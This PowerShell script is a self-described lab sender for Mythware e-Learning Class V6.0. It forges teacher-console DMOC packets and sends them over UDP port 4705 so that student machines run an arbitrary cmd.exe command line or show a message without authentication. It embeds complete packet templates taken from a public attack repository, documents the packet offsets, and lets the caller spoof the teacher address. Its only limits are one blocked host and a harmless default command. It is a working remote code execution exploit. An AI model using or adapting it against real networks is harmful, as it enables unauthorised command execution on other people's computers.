<#
  dmoc_send.ps1  --  Mythware e-Learning Class V6.0  DMOC / UDP 4705  lab sender
  ==========================================================================
  Purpose : low-risk lab experiment. Builds a DMOC transaction packet exactly
            like the teacher console and sends it to a student client, to test
            whether the student executes it WITHOUT any handshake/authentication.

  Templates are NOT hand-typed: both byte arrays were parsed programmatically
  out of the upstream source (ht0Ruial/Jiyu_udp_attack, Jiyu_udp_attack.py,
  `store = [[...],[...],...]`) by tools/extract_dmoc_templates.py and are
  embedded below as literal hex. -SelfTest re-parses the upstream file and the
  extracted JSON and compares byte-for-byte, reporting the first differing
  offset.

  Packet layout (verified against the dotcubecn field-annotation gist):
    0x00  'DMOC'                      magic
    0x04  00 00 01 00                 version
    0x08  u32 le  total_len - 28      payload length
    0x0C  16 bytes                    transaction GUID (random per transaction)
    0x1C  u32 le  20000               constant (20000)
    0x20  IPv4    teacher address     <-- rewritten by -TeacherIp
    0x24  u32 le  total_len - 41      constant for the template length
    0x28  u32 le  total_len - 41
    0x2C  u32 le  2048 (msg) / 512 (exec)
    0x30  u32 le  0
    0x34  u32 le  5 (msg) / 15 (exec)  command id
    0x38  msg mode : UTF-16LE message text  (898 bytes available)
    0x38  exec mode: UTF-16LE program path  (template: C:\Windows\system32\cmd.exe)
    0x242 exec mode: UTF-16LE command line  (314 bytes available)

  HARD LIMITS BAKED IN
    * target 192.168.100.108 (the teacher machine) is refused outright
    * only 'exec' and 'msg' exist; reboot / shutdown / closeproc are not
      implemented anywhere in this file
#>
[CmdletBinding()]
param(
    [string] $Target,
    [int]    $Port      = 4705,
    [ValidateSet('exec','msg')]
    [string] $Mode      = 'exec',
    [string] $Command   = 'cmd.exe /c echo DSH-V1 > C:\Users\admin\dshtest\dshv1.txt',
    [string] $Message   = 'DSH-V2-TEST',
    [string] $TeacherIp = '192.168.100.108',
    [string] $Source    = '192.168.100.157',
    [int]    $Repeat    = 1,
    [int]    $IntervalMs = 1000,
    [switch] $DryRun,
    [switch] $SelfTest,
    [switch] $NewGuid,
    [string] $LogPath   = '',
    [ValidateSet('args','split')]
    [string] $ExecLayout = 'args',
    [string] $ProgramDir  = 'C:\Windows\system32\',
    [string] $ProgramName = 'cmd.exe'
)

$ErrorActionPreference = 'Stop'
Set-StrictMode -Version 2.0

# --------------------------------------------------------------------------
# constants / embedded templates
# --------------------------------------------------------------------------
$script:OFF_TEACHER_IP = 32      # 0x20  (NOT 0x1C: +0x1C holds u32 20000)
$script:OFF_MSG_STR    = 56      # 0x38
$script:OFF_EXEC_STR   = 578     # 0x242
$script:MSG_STR_ROOM   = 898     # 56  .. 953  all zero in template
$script:EXEC_STR_ROOM  = 314     # 578 .. 891  next non-zero byte is at 892
$script:OFF_EXEC_PATH  = 60      # 0x3C  template: C:\Windows\system32\cmd.exe
$script:OFF_EXEC_DIR   = 60      # 0x3C  split layout: program directory
$script:OFF_EXEC_NAME  = 108     # 0x6C  split layout: program name
$script:OFF_EXEC_PREFIX = 572    # 0x23C the template already holds '/c ' here
$script:REFUSE_TARGETS = @('192.168.100.108')   # teacher host - never touched

$script:MsgHex = @'
444d4f43000001009e0300001041affba0e7524091dc27a3b6f9292e204e0000
c0a8508191030000910300000008000000000000050000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000
'@

$script:ExecHex = @'
444d4f43000001006e0300005b682b256f61644da792f04700c5a40e204e0000
c0a86486610300006103000000020000000000000f0000000100000043003a00
5c00570069006e0064006f00770073005c00730079007300740065006d003300
32005c0063006d0064002e006500780065000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
000000000000000000000000000000000000000000000000000000002f006300
2000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000001000000
01000000000000000000
'@

# --------------------------------------------------------------------------
# helpers
# --------------------------------------------------------------------------
function ConvertFrom-HexString {
    param([Parameter(Mandatory)][string] $Hex)
    $h = ($Hex -replace '\s', '')
    if ($h.Length % 2 -ne 0) { throw "hex length is odd: $($h.Length)" }
    $b = New-Object 'byte[]' ($h.Length / 2)
    for ($i = 0; $i -lt $b.Length; $i++) {
        $b[$i] = [Convert]::ToByte($h.Substring($i * 2, 2), 16)
    }
    , $b
}

function Get-TemplateBytes {
    param([ValidateSet('msg','exec')][string] $Kind)
    $hex = $script:MsgHex
    if ($Kind -eq 'exec') { $hex = $script:ExecHex }
    ConvertFrom-HexString -Hex $hex
}

function Get-HexDump {
    param([byte[]] $Bytes, [int] $PerLine = 16)
    $sb = New-Object System.Text.StringBuilder
    for ($o = 0; $o -lt $Bytes.Length; $o += $PerLine) {
        $n = [Math]::Min($PerLine, $Bytes.Length - $o)
        $line = ''
        for ($i = 0; $i -lt $n; $i++) { $line += ('{0:x2}' -f $Bytes[$o + $i]) }
        [void]$sb.AppendLine(('{0:x4}  {1}' -f $o, $line))
    }
    $sb.ToString().TrimEnd()
}

function Get-GuidField {
    param([byte[]] $Bytes)
    $s = ''
    for ($i = 0; $i -lt 16; $i++) { $s += ('{0:x2}' -f $Bytes[12 + $i]) }
    $s
}

# --------------------------------------------------------------------------
# packet builder
# --------------------------------------------------------------------------
function New-DmocPacket {
    param(
        [ValidateSet('msg','exec')][string] $Kind,
        [string] $Text,
        [string] $TeacherAddress,
        [ValidateSet('args','split')][string] $Layout = 'args',
        [string] $Dir  = 'C:\Windows\system32\',
        [string] $Name = 'cmd.exe',
        [switch] $RandomizeGuid
    )

    $bytes = Get-TemplateBytes -Kind $Kind
    $bytes = [byte[]] $bytes.Clone()   # never mutate the template

    # teacher address (network byte order, 4 bytes)
    $ip = [System.Net.IPAddress]::Parse($TeacherAddress)
    $ipb = $ip.GetAddressBytes()
    if ($ipb.Length -ne 4) { throw "TeacherIp must be IPv4: $TeacherAddress" }
    [Array]::Copy($ipb, 0, $bytes, $script:OFF_TEACHER_IP, 4)

    # optional fresh GUID (bytes 12..27)
    if ($RandomizeGuid) {
        $g = [Guid]::NewGuid().ToByteArray()
        [Array]::Copy($g, 0, $bytes, 12, 16)
    }

    # UTF-16LE payload string
    if ($Kind -eq 'exec') {
        $off = $script:OFF_EXEC_STR; $room = $script:EXEC_STR_ROOM
    } else {
        $off = $script:OFF_MSG_STR;  $room = $script:MSG_STR_ROOM
    }
    # exec layout 'split': JiYuTrainer (JyUdpAttack.h) keeps the program
    # directory at 0x3C and the program name at 0x6C instead of one full path.
    # Every byte between 0x3C and the command field is zero in both templates,
    # so the block is cleared before the two fields are written.
    if ($Kind -eq 'exec' -and $Layout -eq 'split') {
        for ($i = $script:OFF_EXEC_PATH; $i -lt $script:OFF_EXEC_PREFIX; $i++) { $bytes[$i] = 0 }
        $db = [System.Text.Encoding]::Unicode.GetBytes($Dir)
        if (($script:OFF_EXEC_DIR + $db.Length + 2) -gt $script:OFF_EXEC_NAME) {
            throw "ProgramDir too long: $Dir"
        }
        [Array]::Copy($db, 0, $bytes, $script:OFF_EXEC_DIR, $db.Length)
        $nb = [System.Text.Encoding]::Unicode.GetBytes($Name)
        if (($script:OFF_EXEC_NAME + $nb.Length + 2) -gt $script:OFF_EXEC_STR) {
            throw "ProgramName too long: $Name"
        }
        [Array]::Copy($nb, 0, $bytes, $script:OFF_EXEC_NAME, $nb.Length)
    }

    $encoded = [System.Text.Encoding]::Unicode.GetBytes($Text)
    if ($encoded.Length + 2 -gt $room) {
        throw ("payload too long for {0} region: {1} chars = {2} bytes, room {3} bytes (= {4} chars incl. NUL)" -f `
                $Kind, $Text.Length, $encoded.Length, $room, ($room / 2))
    }
    [Array]::Copy($encoded, 0, $bytes, $off, $encoded.Length)
    $bytes[$off + $encoded.Length] = 0
    $bytes[$off + $encoded.Length + 1] = 0

    , $bytes
}

# --------------------------------------------------------------------------
# CSV bookkeeping
# --------------------------------------------------------------------------
function Write-DmocLog {
    param([string] $Path, [hashtable] $Row)
    if ([string]::IsNullOrWhiteSpace($Path)) { return }
    $dir = [System.IO.Path]::GetDirectoryName($Path)
    if ($dir -and -not (Test-Path -LiteralPath $dir)) {
        New-Item -ItemType Directory -Path $dir -Force | Out-Null
    }
    $fresh = -not (Test-Path -LiteralPath $Path)
    $obj = New-Object psobject -Property $Row
    if ($fresh) {
        $obj | Select-Object Time, Mode, Target, Port, Length, Guid, Note |
            Export-Csv -LiteralPath $Path -NoTypeInformation -Encoding UTF8
    } else {
        $obj | Select-Object Time, Mode, Target, Port, Length, Guid, Note |
            Export-Csv -LiteralPath $Path -NoTypeInformation -Encoding UTF8 -Append
    }
}

# --------------------------------------------------------------------------
# self test: embedded literal  ==  upstream-extracted arrays, byte for byte
# --------------------------------------------------------------------------
function Get-ArraysFromPython {
    param([Parameter(Mandatory)][string] $Path)
    $latin1 = [System.Text.Encoding]::GetEncoding(28591)
    $text = $latin1.GetString([System.IO.File]::ReadAllBytes($Path))
    $m = [regex]::Match($text, '(?m)^store\s*=\s*\[')
    if (-not $m.Success) { throw "no 'store = [' in $Path" }
    $start = $m.Index + $m.Length - 1
    $depth = 0; $end = -1
    for ($i = $start; $i -lt $text.Length; $i++) {
        $c = $text[$i]
        if ($c -eq '[') { $depth++ }
        elseif ($c -eq ']') { $depth--; if ($depth -eq 0) { $end = $i; break } }
    }
    if ($end -lt 0) { throw "unbalanced brackets in $Path" }
    $block = $text.Substring($start, $end - $start + 1)
    $out = New-Object System.Collections.ArrayList
    foreach ($g in [regex]::Matches($block, '\[([^\[\]]*)\]')) {
        $nums = New-Object 'System.Collections.Generic.List[byte]'
        foreach ($t in [regex]::Matches($g.Groups[1].Value, '0x[0-9a-fA-F]{1,2}|\b\d{1,3}\b')) {
            $tok = $t.Value
            if ($tok.StartsWith('0x')) { $v = [Convert]::ToInt32($tok.Substring(2), 16) }
            else { $v = [Convert]::ToInt32($tok, 10) }
            if ($v -lt 0 -or $v -gt 255) { throw "byte out of range in $Path : $tok" }
            $nums.Add([byte]$v)
        }
        [void]$out.Add($nums.ToArray())
    }
    , $out.ToArray()
}

function Invoke-DmocSelfTest {
    $root = $PSScriptRoot
    if ([string]::IsNullOrWhiteSpace($root)) { $root = (Get-Location).Path }
    $pyPath = Join-Path $root '_upstream_Jiyu_udp_attack.py'
    $jsonPath = Join-Path $root 'dmoc_templates.json'

    $pass = 0; $fail = 0; $skip = 0
    $lines = New-Object System.Collections.ArrayList
    function Add-Check {
        param([string] $Name, [bool] $Ok, [string] $Detail)
        if ($Ok) { $script:tPass++ } else { $script:tFail++ }
        [void]$lines.Add(('{0}  {1}{2}' -f $(if ($Ok) { 'PASS' } else { 'FAIL' }), $Name, $(if ($Detail) { '  [' + $Detail + ']' } else { '' })))
    }
    $script:tPass = 0; $script:tFail = 0

    $msg = Get-TemplateBytes -Kind 'msg'
    $exe = Get-TemplateBytes -Kind 'exec'

    Add-Check 'msg template length == 954' ($msg.Length -eq 954) ("got $($msg.Length)")
    Add-Check 'exec template length == 906' ($exe.Length -eq 906) ("got $($exe.Length)")

    # ---- structural invariants -------------------------------------------------
    foreach ($pair in @(@('msg', $msg), @('exec', $exe))) {
        $k = $pair[0]; $b = $pair[1]
        Add-Check "$k magic == 'DMOC'" (($b[0] -eq 0x44) -and ($b[1] -eq 0x4d) -and ($b[2] -eq 0x4f) -and ($b[3] -eq 0x43)) ''
        Add-Check "$k version == 0x00010000" (($b[4] -eq 0) -and ($b[5] -eq 0) -and ($b[6] -eq 1) -and ($b[7] -eq 0)) ''
        $lenField = [BitConverter]::ToUInt32($b, 8)
        Add-Check "$k length field == total-28" ($lenField -eq ($b.Length - 28)) ("field=$lenField total=$($b.Length)")
        $c = [BitConverter]::ToUInt32($b, 28)
        Add-Check "$k +0x1C == 20000" ($c -eq 20000) ("got $c")
        $t1 = [BitConverter]::ToUInt32($b, 36)
        Add-Check "$k +0x24 == total-41" ($t1 -eq ($b.Length - 41)) ("got $t1")
        $t2 = [BitConverter]::ToUInt32($b, 40)
        Add-Check "$k +0x28 == +0x24" ($t2 -eq $t1) ("$t1 vs $t2")
        if ($k -eq 'msg') {
            Add-Check "$k +0x34 cmd id == 5" ([BitConverter]::ToUInt32($b, 52) -eq 5) ("got $([BitConverter]::ToUInt32($b, 52))")
            Add-Check "$k +0x2C == 2048" ([BitConverter]::ToUInt32($b, 44) -eq 2048) ''
        } else {
            Add-Check "$k +0x34 cmd id == 15" ([BitConverter]::ToUInt32($b, 52) -eq 15) ("got $([BitConverter]::ToUInt32($b, 52))")
            Add-Check "$k +0x2C == 512" ([BitConverter]::ToUInt32($b, 44) -eq 512) ''
        }
    }
    # exec-specific: program path field must be a NUL-terminated UTF-16 path
    $p = [System.Text.Encoding]::Unicode.GetString($exe, 60, 64)
    $pz = $p.Substring(0, $p.IndexOf([char]0))
    Add-Check 'exec program path @0x3C ends with cmd.exe' ($pz.ToLower().EndsWith('cmd.exe')) $pz

    # ---- 1) compare against the JSON produced by the extractor ---------------
    $jsonOk = $false
    if (Test-Path -LiteralPath $jsonPath) {
        $j = Get-Content -LiteralPath $jsonPath -Raw -Encoding UTF8 | ConvertFrom-Json
        $jm = ConvertFrom-HexString -Hex $j.msg.hex
        $je = ConvertFrom-HexString -Hex $j.exec.hex
        Add-Check 'json msg length 954' ($jm.Length -eq 954) ("got $($jm.Length)")
        Add-Check 'json exec length 906' ($je.Length -eq 906) ("got $($je.Length)")
        foreach ($pair in @(@('msg', $jm, $msg), @('exec', $je, $exe))) {
            $k = $pair[0]; $a = $pair[1]; $b = $pair[2]
            $diff = -1
            $n = [Math]::Min($a.Length, $b.Length)
            for ($i = 0; $i -lt $n; $i++) { if ($a[$i] -ne $b[$i]) { $diff = $i; break } }
            if ($diff -lt 0 -and $a.Length -ne $b.Length) { $diff = $n }
            Add-Check "json vs embedded $k byte-identical" ($diff -lt 0) ("first diff offset " + $diff)
            $h = [System.Security.Cryptography.SHA256]::Create()
            $hh = [BitConverter]::ToString($h.ComputeHash($b)).Replace('-', '').ToLower()
            Add-Check "embedded $k sha256 matches json" ($hh -eq $j.$k.sha256) $hh
        }
        $jsonOk = $true
    } else {
        $skip++
        [void]$lines.Add("SKIP  json compare  [$jsonPath missing]")
    }

    # ---- 2) compare against the upstream python source ----------------------
    if (Test-Path -LiteralPath $pyPath) {
        $arrs = Get-ArraysFromPython -Path $pyPath
        Add-Check 'upstream has >= 2 arrays' ($arrs.Count -ge 2) ("got $($arrs.Count)")
        if ($arrs.Count -ge 2) {
            Add-Check 'upstream[0] length 954' ($arrs[0].Length -eq 954) ("got $($arrs[0].Length)")
            Add-Check 'upstream[1] length 906' ($arrs[1].Length -eq 906) ("got $($arrs[1].Length)")
            foreach ($pair in @(@('msg', $arrs[0], $msg), @('exec', $arrs[1], $exe))) {
                $k = $pair[0]; $a = $pair[1]; $b = $pair[2]
                $diff = -1
                $n = [Math]::Min($a.Length, $b.Length)
                for ($i = 0; $i -lt $n; $i++) { if ($a[$i] -ne $b[$i]) { $diff = $i; break } }
                if ($diff -lt 0 -and $a.Length -ne $b.Length) { $diff = $n }
                Add-Check "upstream vs embedded $k byte-identical" ($diff -lt 0) ("first diff offset " + $diff)
            }
        }
    } else {
        $skip++
        [void]$lines.Add("SKIP  upstream compare  [$pyPath missing]")
    }

    # ---- 3) builder sanity --------------------------------------------------
    $probe = New-DmocPacket -Kind 'exec' -Text 'X' -TeacherAddress '192.168.100.108'
    Add-Check 'built exec packet keeps length 906' ($probe.Length -eq 906) ("got $($probe.Length)")
    Add-Check 'built exec packet carries teacher ip' (($probe[32] -eq 192) -and ($probe[33] -eq 168) -and ($probe[34] -eq 100) -and ($probe[35] -eq 108)) ''
    Add-Check 'exec string written at 0x242' (($probe[578] -eq 0x58) -and ($probe[579] -eq 0)) ''
    $probe2 = New-DmocPacket -Kind 'msg' -Text 'AB' -TeacherAddress '192.168.100.157'
    Add-Check 'msg string written at 0x38' (($probe2[56] -eq 0x41) -and ($probe2[57] -eq 0) -and ($probe2[58] -eq 0x42) -and ($probe2[59] -eq 0)) ''
    Add-Check 'msg packet keeps length 954' ($probe2.Length -eq 954) ''
    $overflowThrew = $false
    try { [void](New-DmocPacket -Kind 'exec' -Text ('A' * 200) -TeacherAddress '192.168.100.108') }
    catch { $overflowThrew = $true }
    Add-Check 'exec region overflow is rejected' $overflowThrew ''

    [void]$lines.Add('')
    [void]$lines.Add(("RESULT  PASS={0}  FAIL={1}  SKIP={2}" -f $script:tPass, $script:tFail, $skip))
    foreach ($l in $lines) { Write-Host $l }
    if ($script:tFail -gt 0) { return $false }
    return $true
}

# --------------------------------------------------------------------------
# main
# --------------------------------------------------------------------------
if ($SelfTest) {
    $ok = Invoke-DmocSelfTest
    if ($ok) { exit 0 } else { exit 1 }
}

if ([string]::IsNullOrWhiteSpace($Target)) {
    throw 'Target is required (e.g. -Target 192.168.100.165). Use -SelfTest to only run self checks, or -DryRun with a placeholder target.'
}

if ($script:REFUSE_TARGETS -contains $Target) {
    throw "refusing to send to $Target : that is the teacher machine, hard out of scope for this lab"
}

if ($Repeat -lt 1) { throw 'Repeat must be >= 1' }
if ($IntervalMs -lt 0) { throw 'IntervalMs must be >= 0' }

$text = $Message
if ($Mode -eq 'exec') { $text = $Command }

$packet = New-DmocPacket -Kind $Mode -Text $text -TeacherAddress $TeacherIp -Layout $ExecLayout -Dir $ProgramDir -Name $ProgramName -RandomizeGuid:$NewGuid
$guid = Get-GuidField -Bytes $packet

Write-Host '---------------- dmoc_send ----------------'
Write-Host ("Mode       : {0}" -f $Mode)
Write-Host ("Target     : {0}:{1}  (udp)" -f $Target, $Port)
Write-Host ("Source bind: {0}" -f $Source)
Write-Host ("TeacherIp  : {0}  (written at +0x20)" -f $TeacherIp)
Write-Host ("Length     : {0} bytes" -f $packet.Length)
Write-Host ("Guid       : {0}" -f $guid)
Write-Host ("Repeat     : {0}  IntervalMs: {1}" -f $Repeat, $IntervalMs)
if ($Mode -eq 'exec') {
    Write-Host ("Command    : {0}" -f $Command)
    if ($ExecLayout -eq 'split') { Write-Host ("ExecLayout : split  dir='{0}' name='{1}'" -f $ProgramDir, $ProgramName) }
    else { Write-Host ("ExecLayout : args   (template path field kept: C:\Windows\system32\cmd.exe)") }
} else { Write-Host ("Message    : {0}" -f $Message) }

if ($DryRun) {
    Write-Host '----------- full packet hex (dry run, nothing sent) -----------'
    Write-Host (Get-HexDump -Bytes $packet)
    Write-Host 'DryRun: no socket opened, no log written.'
    exit 0
}

$sock = New-Object System.Net.Sockets.Socket(
    [System.Net.Sockets.AddressFamily]::InterNetwork,
    [System.Net.Sockets.SocketType]::Dgram,
    [System.Net.Sockets.ProtocolType]::Udp)
try {
    $srcEp = New-Object System.Net.IPEndPoint([System.Net.IPAddress]::Parse($Source), 0)
    $sock.Bind($srcEp)
    $dstEp = New-Object System.Net.IPEndPoint([System.Net.IPAddress]::Parse($Target), $Port)

    for ($i = 1; $i -le $Repeat; $i++) {
        if ($Repeat -gt 1 -and $NewGuid) {
            $packet = New-DmocPacket -Kind $Mode -Text $text -TeacherAddress $TeacherIp -Layout $ExecLayout -Dir $ProgramDir -Name $ProgramName -RandomizeGuid
            $guid = Get-GuidField -Bytes $packet
        }
        $sent = $sock.SendTo($packet, $dstEp)
        $stamp = (Get-Date).ToString('o')
        Write-Host ("[{0}] sent {1}/{2}  {3} bytes -> {4}:{5}" -f $stamp, $i, $Repeat, $sent, $Target, $Port)
        $note = ''
        if ($Mode -eq 'exec') { $note = $Command } else { $note = $Message }
        Write-DmocLog -Path $LogPath -Row @{
            Time = $stamp; Mode = $Mode; Target = $Target; Port = $Port
            Length = $sent; Guid = $guid; Note = $note
        }
        if ($i -lt $Repeat -and $IntervalMs -gt 0) { Start-Sleep -Milliseconds $IntervalMs }
    }
}
finally {
    $sock.Close()
    $sock.Dispose()
}
Write-Host 'done.'
